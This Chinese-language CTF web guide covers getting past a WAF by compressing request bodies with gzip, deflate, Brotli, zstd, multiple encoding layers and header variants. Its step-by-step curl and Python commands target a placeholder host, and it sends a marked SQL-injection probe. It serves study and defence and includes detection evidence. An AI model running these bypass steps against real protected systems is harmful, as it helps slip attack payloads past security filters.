---
title: CTF Web - Content-Encoding 压缩体绕过
categories: ["web"]
topics:
  - Content-Encoding
  - WAF 绕过
  - 请求体压缩
  - gzip
  - 解析差异
signals:
  - WAF 拦截明文请求但压缩后的同内容请求通过
  - 后端能解压 gzip/deflate 而 WAF 日志里 body 是乱码
  - 请求头 Content-Encoding 为 gzip 但 Content-Length 与解压后长度不符
  - 同一 payload 换 br/zstd 编码后拦截率变化
  - 多层 Content-Encoding 只有第一层被 WAF 解码
  - 大小写或重复的 Content-Encoding 头导致前后端理解不一致
  - 分块传输与压缩编码叠加后 WAF 审计字段为空
load_when: 在 WAF 对明文请求稳定拦截、而目标后端框架支持请求体解压时，需要用 Content-Encoding 压缩、多层编码或头部变体判断检测面与业务面是否解码一致时加载。
---

# CTF Web - Content-Encoding 压缩体绕过

> **适用版本**：HTTP/1.1 与 HTTP/2 通用；后端需实际支持请求体解压（如 Node `body-parser` 的 `inflate`、Go/Java 自定义过滤器、Nginx `gunzip`），WAF 版本与解码能力以版本窗口为准。
> **最后更新**：2026-12-14
> **覆盖**：`Content-Encoding` 的语义与解码顺序、gzip/deflate/br/zstd 及多层编码、仅加头不压缩、重复/大小写/空白头、分块与压缩叠加；WAF 检测面与后端业务面不一致时的验证方法。
> **参考**：RFC 9110/9112、MDN、BishopFox Imperva gzip 研究、SafeLine issue 与 CVE-2023-50969，完整链接见文末。
> **边界**：与 `knowledge/web-waf-bypass-parser-discrepancy.md` 的分工：该文讲请求行/头部分割与参数解析差异，本文只讲「请求体被压缩后检测面看不到明文」这一条通道。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

1. **同一段明文 payload 被 WAF 返回 403，压缩成 gzip 后返回业务响应** → WAF 未解码或未完整解码请求体，而后端解码成功，是最直接的信号。
2. **WAF 日志里的 `request_body` 是一串不可读的二进制或为空，但应用日志里出现了完整的 SQL/JSON 关键字** → 两侧对 `Content-Encoding` 的处理不一致，WAF 看的是压缩字节。
3. **请求带 `Content-Encoding: gzip`，`Content-Length` 明显小于解压后的长度，且后端未报 400** → 后端按压缩体读取再解压，长度检查只针对压缩体。
4. **把 `gzip` 换成 `deflate`、`br` 或 `zstd` 后，拦截结果发生变化** → WAF 只支持部分编码，未支持的编码直接跳过检查。
5. **`Content-Encoding: gzip, gzip` 或 `gzip, br` 的多层请求能通过，而单层被拦** → WAF 只解一层，后端按顺序解完所有层，形成解码层数差。
6. **`Content-Encoding: GZIP`、`Content-Encoding: gzip `（尾随空格）或重复头时行为不同** → 头部规范化不一致，WAF 与后端对「是否压缩」判断不同。
7. **`Transfer-Encoding: chunked` 与 `Content-Encoding: gzip` 同时出现时 WAF 审计字段为空** → WAF 在分块重组与解压的顺序上存在缺口。
8. **同一请求在 `Content-Type: application/x-www-form-urlencoded` 与 `application/json` 下拦截率不同** → WAF 的 body 解析器按 Content-Type 分支处理，某些分支不触发解压。
9. **Burp 的重放器显示请求正常，但 curl 直接发送同样字节被 400** → 客户端自动加了 `Content-Length` 或改了编码头，需逐字节对比。
10. **响应头出现 `Vary: Accept-Encoding` 但请求侧没有对应处理** → 说明中间层按内容编码缓存/转发，可能存在缓存与检测面的二次差异。

> **残留证据/检测点**：WAF 访问日志中的 `body` 字段字节数与 `Content-Length` 的差值、后端解压异常栈、应用层收到的明文长度，是判断「谁解了压」的三条证据。

## 核心知识点

### Content-Encoding 的语义与解码顺序

`Content-Encoding` 是端到端的内容编码，描述「实体主体在传输前被怎样压缩」，与逐跳的 `Transfer-Encoding` 是两件事。多个编码按**应用顺序**列出：`Content-Encoding: gzip, br` 表示先 gzip 再 br，接收方必须按相反顺序解码（先 br 再 gzip）。`identity` 表示不编码；空值或缺失表示按原样处理。

关键点在于：HTTP 规范只规定语义，不强制中间件必须解压。WAF、反向代理、应用服务器可以各自决定「解到第几层」。只要 WAF 解到的层数与后端不同，就会产生检测面与业务面的内容差——WAF 检查的是压缩字节或第一层明文，后端执行的是完整解码后的明文。

### 为什么 WAF 会漏看压缩体

WAF 的请求体检查通常依赖一套解析链：先按 `Content-Length`/`Transfer-Encoding` 取字节，再按 `Content-Type` 解析参数，最后按 `Content-Encoding` 解压。任何一步不支持或提前返回，后面的规则就不会命中。常见缺口有四类：**不支持该编码**（只实现 gzip，不实现 br/zstd）、**只解一层**（多层编码只处理第一个）、**大小限制**（解压后超过阈值直接放行或截断）、**解析顺序错误**（先按明文解析参数，再解压，结果参数为空）。

BishopFox 对 Imperva 的研究给出了一个更极端的例子：只在请求里加 `Content-Encoding: gzip` 头、body 并不真正压缩，就能让部分部署的 WAF 跳过 body 检查。这类行为依赖 WAF 与后端的容错差异，并非所有版本都成立，必须实测确认。

### 后端支持矩阵：谁会自动解压

不是所有后端都会解压请求体。Node.js 的 `body-parser` 在 `inflate: true`（默认）时支持 gzip/deflate；Go 标准库的 `http.Request.Body` 不会自动解压，需要业务代码调用 `gzip.NewReader`；Java Servlet 容器默认不解压请求体，Spring Boot 也没有内置请求解压过滤器；Nginx 需要显式启用 `ngx_http_gunzip_module` 并配置 `gunzip on`；PHP 的 `php://input` 是原始字节，需要 `zlib_decode` 手动处理。

因此这条通道的成立条件是「WAF 不解 + 后端解」。CTF 题通常会在题干或源码里给出一个自定义解压过滤器，或者用 Nginx `gunzip` 把压缩体透传给后端；真实目标则要看框架与网关配置。盲目发送压缩体只会得到 400 或乱码。

### 多层编码与头部变体

多层编码的价值在于放大「解码层数差」：WAF 只解一层时，第二层仍是乱码；后端如果循环解码，就能拿到完整明文。构造时注意顺序：先压最内层，再压外层，头部按应用顺序写。`gzip, gzip` 需要两次 gzip；`gzip, br` 需要先 gzip 再 brotli。

头部变体包括大小写（`GZIP`/`GZip`）、尾随空格、重复头（两个 `Content-Encoding` 行）、逗号分隔中的空项、以及 `x-gzip` 这类别名。不同实现的规范化策略不同：有的按大小写不敏感匹配，有的只认小写；有的把重复头合并成列表，有的取第一个。测试时要一次只改一个变量，否则无法归因。

### 与 Transfer-Encoding、Content-Length 的交互

`Transfer-Encoding: chunked` 决定消息体的分帧，`Content-Encoding` 决定分帧之后的内容压缩。正确的处理顺序是「先去 chunked 分帧，再按 Content-Encoding 解压」。如果 WAF 先解压再分帧，或只处理固定长度而忽略 chunked，就会看到错误的字节流。

另一个常见问题是 `Content-Length` 与压缩体的关系：它应等于压缩后的字节数，不是解压后的长度。某些 WAF 会用 `Content-Length` 截断读取，后端却读到完整 chunked 体，形成长度差；这类差异与请求走私的边界相邻，但本文只讨论压缩体检查绕过，不展开分帧走私。

**残留证据/检测点**：WAF 日志的 body 长度、后端解压后的参数长度、`Content-Encoding` 原始头（含重复与大小写）三者对不上，是最可靠的排查入口。

### 时效性：当前版本窗口与失效分层

| 技术 | 引入版本 | 生效条件 | 2025–2026 现状 |
| --- | --- | --- | --- |
| 单层 gzip 压缩体 | HTTP/1.1 起 | WAF 不支持 gzip 解码或跳过 body | 条件可用；主流 WAF 多已支持 gzip，需实测 |
| `deflate` 压缩体 | HTTP/1.1 起 | WAF 只实现 gzip | 条件可用；部分 WAF 对 deflate 支持不完整 |
| `br` 压缩体 | Brotli（RFC 7932） | WAF 未实现 brotli 请求解压 | 条件可用；浏览器场景常见，WAF 支持度参差 |
| `zstd` 压缩体 | RFC 8878 | WAF 未实现 zstd 请求解压 | 条件可用；新版本 WAF 逐步支持 |
| 多层 `gzip, gzip` | — | WAF 只解一层、后端循环解 | 条件可用；取决于后端是否循环解码 |
| 仅加 `Content-Encoding: gzip` 头不压缩 | — | WAF 见头即跳过、后端容错忽略 | 多数已失效；仅特定版本/部署成立 |
| 重复/大小写头变体 | — | 两端规范化策略不同 | 条件可用；需逐版本实测 |
| chunked + gzip 叠加 | HTTP/1.1 | WAF 分帧与解压顺序有缺口 | 条件可用；与走私检测边界重叠 |

## 攻击链与解题流程

### Step 1：确认 WAF 行为与后端解压能力

**目的**：用无害内容分别测试「明文 / gzip / deflate / br」四种发送方式，确认 WAF 是否拦截、后端是否能解压，避免把 400 误判成绕过成功。

**命令**：

```bash
# 明文基线：应被 WAF 拦截（403/406）或被业务正常处理
curl -sS -o /dev/null -w 'plain:%{http_code}\n' \
  -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  --data-binary '{"q":"benign-baseline"}'

# gzip 基线：body 真压缩，观察状态码与响应差异
printf '%s' '{"q":"benign-baseline"}' | gzip -c > /tmp/benign.json.gz
curl -sS -o /dev/null -w 'gzip:%{http_code}\n' \
  -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: gzip' \
  --data-binary @/tmp/benign.json.gz
```

**失败分支**：gzip 返回 400/415，说明后端不解压或拒绝该编码，这条通道不成立；gzip 与明文都返回 403，说明 WAF 已解码并拦截，需要换多层编码或其他变体；两者都 200 但响应无差异，可能命中了缓存，加随机参数重试。

### Step 2：建立拦截基线并定位检测点

**目的**：用一条明确会被拦截的明文 payload 确认 WAF 规则生效，再对比压缩后的同内容请求，证明差异来自 body 检查而非其他因素。

**命令**：

```bash
# 明文恶意标记（仅用于本地测试的占位内容，不是可直接使用的 payload）
printf '%s' '{"q":"<marker>OR 1=1</marker>"}' > /tmp/probe.txt
curl -sS -o /dev/null -w 'plain:%{http_code}\n' \
  -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  --data-binary @/tmp/probe.txt

# 同内容 gzip
gzip -c /tmp/probe.txt > /tmp/probe.txt.gz
curl -sS -o /dev/null -w 'gzip:%{http_code}\n' \
  -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: gzip' \
  --data-binary @/tmp/probe.txt.gz
```

**失败分支**：两者都 403，WAF 已解 gzip，进入多层编码或换编码测试；两者都 200，说明该 payload 本身不触发规则，换检测点而不是继续加压；gzip 返回 500，查看后端解压异常，可能是流未读完或 CRC 校验失败。

### Step 3：构造多层编码请求

**目的**：利用「WAF 只解一层、后端解多层」的差异，把真正的检测内容放在第二层，验证是否能穿过 body 检查。

**命令**：

```python
# 构造双层 gzip：先内层，再外层；头部按应用顺序写 gzip, gzip
import gzip

raw = open("/tmp/probe.txt", "rb").read()
inner = gzip.compress(raw, mtime=0)
outer = gzip.compress(inner, mtime=0)
open("/tmp/probe.txt.gz2", "wb").write(outer)
print("raw", len(raw), "inner", len(inner), "outer", len(outer))
```

```bash
curl -sS -i -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: gzip, gzip' \
  --data-binary @/tmp/probe.txt.gz2
```

**失败分支**：返回 400 且日志提示 "invalid gzip header"，说明后端只解一层或按单层处理，改用 `gzip, br` 等不同组合；WAF 直接 403，说明它能递归解码，放弃多层路线；返回 200 但业务报 JSON 解析错误，说明解压成功但 Content-Type 或字符集不对。

### Step 4：切换编码族与头部变体

**目的**：在多层被拦时，逐个测试 `deflate`、`br`、`zstd` 与头部大小写/重复，找到 WAF 未覆盖的解码分支。

**命令**：

```bash
# deflate（zlib 包装）与 raw deflate 都试一次
python3 - <<'PY'
import zlib
raw = open('/tmp/probe.txt','rb').read()
open('/tmp/probe.zlib','wb').write(zlib.compress(raw))
open('/tmp/probe.raw','wb').write(zlib.compress(raw)[2:-4])
PY
curl -sS -o /dev/null -w 'deflate:%{http_code}\n' -X POST http://target/api/search \
  -H 'Content-Type: application/json' -H 'Content-Encoding: deflate' \
  --data-binary @/tmp/probe.zlib
```

```bash
# brotli（需安装 brotli CLI）与 zstd（需安装 zstd CLI）
brotli -c /tmp/probe.txt > /tmp/probe.br
curl -sS -o /dev/null -w 'br:%{http_code}\n' -X POST http://target/api/search \
  -H 'Content-Type: application/json' -H 'Content-Encoding: br' \
  --data-binary @/tmp/probe.br

zstd -q -c /tmp/probe.txt > /tmp/probe.zst
curl -sS -o /dev/null -w 'zstd:%{http_code}\n' -X POST http://target/api/search \
  -H 'Content-Type: application/json' -H 'Content-Encoding: zstd' \
  --data-binary @/tmp/probe.zst
```

**失败分支**：400 说明后端不支持该编码；415 说明 WAF 或网关直接拒绝；200 但内容未生效，检查是否被 CDN 缓存或请求被重定向到静态页；CLI 不存在时先用包管理器确认，禁止在生产目标上安装工具。

### Step 5：确认业务面执行与残留证据

**目的**：区分「WAF 放行但后端没执行」与「真正绕过」；同时收集 WAF 日志、应用日志、响应差异三类证据。

**命令**：

```bash
# 用有业务回显的检测点验证，而不是只看状态码
curl -sS -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  -H 'Content-Encoding: gzip' \
  --data-binary @/tmp/probe.txt.gz | head -c 500

# 对照：同一请求去掉编码头，确认响应差异
curl -sS -X POST http://target/api/search \
  -H 'Content-Type: application/json' \
  --data-binary @/tmp/probe.txt | head -c 500
```

```python
# 只读：解析访问日志，统计同一路径下带 Content-Encoding 的请求与状态码分布
import re
import sys
from collections import Counter

pat = re.compile(r'"\S+ (?P<path>\S+) HTTP/[^"]+" (?P<code>\d{3}) .*?"(?P<ce>[^"]*)"')
counter = Counter()
with open(sys.argv[1], encoding="utf-8", errors="ignore") as fh:
    for line in fh:
        m = pat.search(line)
        if m and m.group("ce"):
            counter[(m.group("path"), m.group("code"), m.group("ce"))] += 1
for key, count in counter.most_common(20):
    print(count, key)
```

**失败分支**：响应与明文一致但 WAF 日志没有记录，说明请求走了另一条链路（CDN/直连），需要确认 DNS 与 `Host`；应用日志里 body 为空，可能是后端在解压前就读取失败，检查 `Content-Length` 是否等于压缩体长度。

## 常见变体与绕过

1. **单层 gzip**：最基础形态，WAF 不支持 gzip 解码时直接生效；现代 WAF 多已覆盖，需实测。
2. **deflate（zlib 包装）**：部分 WAF 只实现 gzip，对 deflate 直接跳过；注意 zlib 头与 raw deflate 的差异。
3. **Brotli（br）**：浏览器常用，WAF 请求侧支持度参差；压缩率高于 gzip，适合大 body。
4. **zstd**：较新的压缩算法，老版本 WAF 未实现；需后端与客户端都支持。
5. **多层 `gzip, gzip`**：利用解码层数差，WAF 只解一层时第二层仍是乱码；后端需循环解码。
6. **混合多层 `gzip, br`**：不同编码族组合，测试 WAF 是否按顺序逐层解码。
7. **仅加 `Content-Encoding: gzip` 头不压缩**：依赖 WAF 见头跳过、后端容错忽略；多数版本已失效，只在特定部署成立。
8. **重复 `Content-Encoding` 头**：两个头行分别写 `identity` 与 `gzip`，不同实现取值不同，形成判断分歧。
9. **大小写/空白变体**：`GZIP`、`gzip `、`gzip,` 等，测试头部规范化差异；一次只改一个变量。
10. **chunked + gzip**：先分块再压缩或先压缩再分块，顺序不同结果不同；与请求走私的检测边界相邻。
11. **`Content-Type` 分支**：同一压缩体在 `application/json` 与 `x-www-form-urlencoded` 下走不同解析器，拦截率可能不同。
12. **multipart 分段编码**：在单个 part 内使用 `Content-Encoding`，部分 WAF 只检查顶层头，不解析分段编码。

## 工具与脚本模板

| 工具/模板 | 用途 | 读写属性 | 关键点 |
| --- | --- | --- | --- |
| `curl` | 发送原始压缩体 | 只读/发包 | 必须用 `--data-binary`，避免 `-d` 改字节 |
| `gzip` | gzip 压缩/解压 | 读写文件 | `-c` 输出到 stdout，`-n` 不写时间戳 |
| Python `zlib` | deflate/zlib 构造 | 读写文件 | 注意 zlib 包装与 raw deflate 的区别 |
| Python `gzip` | 可控 mtime 的 gzip | 读写文件 | `mtime=0` 便于复现 |
| `brotli` CLI | br 压缩 | 读写文件 | 需目标后端支持 br 请求解压 |
| `zstd` CLI | zstd 压缩 | 读写文件 | 老 WAF 常不支持 |
| Burp Suite | 手工改头/重放 | 只读/发包 | 关闭自动 `Content-Length` 修正以便对比 |
| mitmproxy | 批量改编码头 | 只读/代理 | 适合验证多编码矩阵 |
| WAF 访问日志 | 看 body 字段与状态码 | 只读 | 关注 body 长度与 `Content-Length` 差异 |
| `tcpdump` | 抓原始字节 | 只读 | 确认实际发送的是压缩体 |
| 下方 Python 脚本 | 编码矩阵生成 | 只读（生成到临时文件） | 一次生成多编码样本，便于批量测试 |

```python
#!/usr/bin/env python3
# 只读脚本：把给定文本生成 gzip/deflate/br/zstd 多编码样本到临时目录。
# 用法：python3 encode_matrix.py input.txt outdir
import gzip
import os
import sys
import zlib

def main(src: str, outdir: str) -> int:
    raw = open(src, "rb").read()
    os.makedirs(outdir, exist_ok=True)
    open(os.path.join(outdir, "body.gzip"), "wb").write(gzip.compress(raw, mtime=0))
    open(os.path.join(outdir, "body.zlib"), "wb").write(zlib.compress(raw))
    open(os.path.join(outdir, "body.raw-deflate"), "wb").write(zlib.compress(raw)[2:-4])
    print("wrote gzip/zlib/raw-deflate to", outdir)
    return 0

if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1], sys.argv[2]))
```

**残留证据/检测点**：WAF 日志 body 字节数、后端解压后的参数长度、原始 `Content-Encoding` 头（含重复与大小写），三者的不一致程度决定绕过是否真实成立。

## 易错点与验证

| 现象 | 常见误判 | 验证方法 | 结论 |
| --- | --- | --- | --- |
| gzip 请求返回 400 | 认为 WAF 拦截 | 看响应体是 WAF 页面还是后端异常栈 | 后端不解压也会 400，需区分来源 |
| gzip 请求返回 200 但无效果 | 认为绕过成功 | 用有回显的检测点验证业务执行 | 200 只代表请求被接收，不代表 payload 生效 |
| 明文与压缩都 403 | 认为编码无效 | 换 br/zstd/多层再测 | WAF 可能已支持 gzip 解码 |
| 多层 gzip 返回 400 | 认为后端不支持 | 看异常是 "invalid header" 还是 "unexpected EOF" | 可能只解一层，换编码组合 |
| 仅加头不压缩返回 200 | 认为通用绕过 | 换目标/版本复测 | 该手法依赖特定 WAF 容错，不具普遍性 |
| `Content-Length` 用了解压后长度 | 认为请求构造正确 | 用 `wc -c` 核对压缩体字节数 | 长度必须等于实际发送的压缩体 |
| 重复头被合并成一个 | 认为变体无效 | 用 `tcpdump` 看线上原始头 | 中间层可能重写头部，需分段测试 |
| br/zstd 请求 415 | 认为编码不支持 | 查 `Accept-Encoding` 与后端配置 | 415 多为网关拒绝，不是 WAF 放行 |

## 进阶方向

1. **WAF 解码器指纹**：用不同编码、不同层数、不同大小构造探测矩阵，根据响应码与日志推断 WAF 的解码实现与版本窗口。
2. **压缩炸弹与资源耗尽**：高压缩比 body 在解压时消耗大量内存，研究 WAF 与后端的解压上限差异，可作为拒绝服务面而非绕过面。
3. **HTTP/2 下的 Content-Encoding**：HTTP/2 没有 chunked，但压缩语义不变；研究 HPACK 与 DATA 帧重组对 WAF 解码顺序的影响。
4. **缓存投毒组合**：`Vary: Accept-Encoding` 与 CDN 缓存键不一致时，压缩体可能被缓存后以错误编码返回给其他用户。
5. **RASP 与 WAF 的解码差**：RASP 在应用层拿到的已是解压后参数，WAF 在网关层拿到的是压缩体，两者日志对账可发现绕过。
6. **自定义解压过滤器的漏洞**：业务自己写的 gzip 过滤器常有流未关闭、长度不校验、异常吞掉等问题，值得单独审计。

## 参考来源

1. [RFC 9110 - Content-Encoding](https://www.rfc-editor.org/rfc/rfc9110#field.content-encoding)（访问于 2026-12-14）
2. [RFC 9112 - Transfer-Encoding](https://www.rfc-editor.org/rfc/rfc9112#section-7)（访问于 2026-12-14）
3. [MDN - Content-Encoding](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Encoding)（访问于 2026-12-14）
4. [BishopFox - Imperva gzip WAF Bypass](https://bishopfox.com/blog/imperva-gzip-waf-bypass)（访问于 2026-12-14）
5. [GitHub - BishopFox/Imperva_gzip_WAF_Bypass](https://github.com/BishopFox/Imperva_gzip_WAF_Bypass)（访问于 2026-12-14）
6. [SafeLine Issue #1222 - Encoded requests bypass WAF](https://github.com/chaitin/SafeLine/issues/1222)（访问于 2026-12-14）
7. [NVD - CVE-2023-50969](https://nvd.nist.gov/vuln/detail/CVE-2023-50969)（访问于 2026-12-14）
8. [RFC 7932 - Brotli Compressed Data Format](https://www.rfc-editor.org/rfc/rfc7932)（访问于 2026-12-14）
9. [RFC 8878 - Zstandard Compression](https://www.rfc-editor.org/rfc/rfc8878)（访问于 2026-12-14）
